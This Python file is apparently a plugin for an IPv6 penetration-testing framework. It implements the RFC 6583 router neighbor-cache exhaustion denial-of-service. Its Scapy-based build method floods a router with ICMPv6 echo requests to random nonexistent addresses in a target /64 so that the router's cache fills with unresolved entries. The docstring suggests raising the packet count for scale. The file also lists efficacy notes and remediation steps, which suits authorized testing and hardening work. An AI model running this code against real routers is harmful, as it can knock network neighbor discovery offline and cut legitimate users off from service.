"""Router neighbor-cache exhaustion (survey 2.2.4) - the off-link NDP DoS.

Root cause: for every packet to an on-link destination without a cache entry, the
router creates an INCOMPLETE neighbor-cache entry, queues the packet, and sends a
Neighbor Solicitation. A sender that addresses packets to many *non-existent* addresses
in a directly-attached /64 makes the router create entries that never complete,
exhausting memory and evicting legitimate entries (RFC 6583). RFC 6583 reports four
nmap sessions from a low-end host were enough to make ND unusable on major routers.

Build ``num`` packets to distinct random addresses in the target /64, forwarded at L2
to the router so it must resolve each. Raise ``--num`` (and/or ``--count``) for scale.
"""
from __future__ import annotations

import ipaddress
import random

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


class CacheExhaust(AttackPlugin):
    id = "nd-cache-exhaust"
    name = "Router neighbor-cache exhaustion"
    category = "nd"
    aliases = ("cache-exhaust", "nce")
    description = (
        "Send traffic to many non-existent addresses in a /64 so the router fills its "
        "neighbor cache with INCOMPLETE entries that never resolve (RFC 6583 DoS)."
    )
    survey_ref = "2.2.4"
    rfc_refs = ("RFC 6583 Sec 3",)
    efficacy = (
        "Off-link DoS only against a router without RFC 6583 mitigations (neighbor-cache "
        "rate-limit, prioritised NDP); neighbor-cache caps or rate-limits absorb it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "the target on-link /64 to sweep",
                         default="2001:db8::/64"),
            PluginOption("router", "the router that will resolve the addresses",
                         default="fe80::1"),
            PluginOption("router-mac", "L2 MAC of the router (else resolved in attack mode)",
                         default=None),
            PluginOption("num", "number of distinct destination addresses to hit",
                         default=1024, type=int),
        ]

    def build(self, ctx: AttackContext) -> list:
        prefix = ctx.opt("prefix", "2001:db8::/64")
        router = ctx.opt("router", "fe80::1")
        num = max(1, int(ctx.opt("num", 1024)))

        net = ipaddress.IPv6Network(prefix, strict=False)
        span = (1 << (128 - net.prefixlen)) - 1
        router_mac = wire.peer_mac(router, ctx.interface, sending=ctx.mode.sends_packets,
                                   explicit=ctx.opt("router-mac"))

        pkts = []
        for _ in range(num):
            dst = str(net.network_address + random.randint(1, span))
            eth = wire.ether_for(router, ctx.src_mac, dst_mac=router_mac)
            pkts.append(eth / IPv6(src=ctx.src_ip, dst=dst, hlim=64) / ICMPv6EchoRequest())
        return pkts

    def remediation(self) -> str:
        return (
            "Apply RFC 6583 mitigations: use /127 on point-to-point links, filter unused "
            "address space, prioritise refreshing existing entries over resolving unknown "
            "ones, and set per-interface neighbor-cache limits."
        )
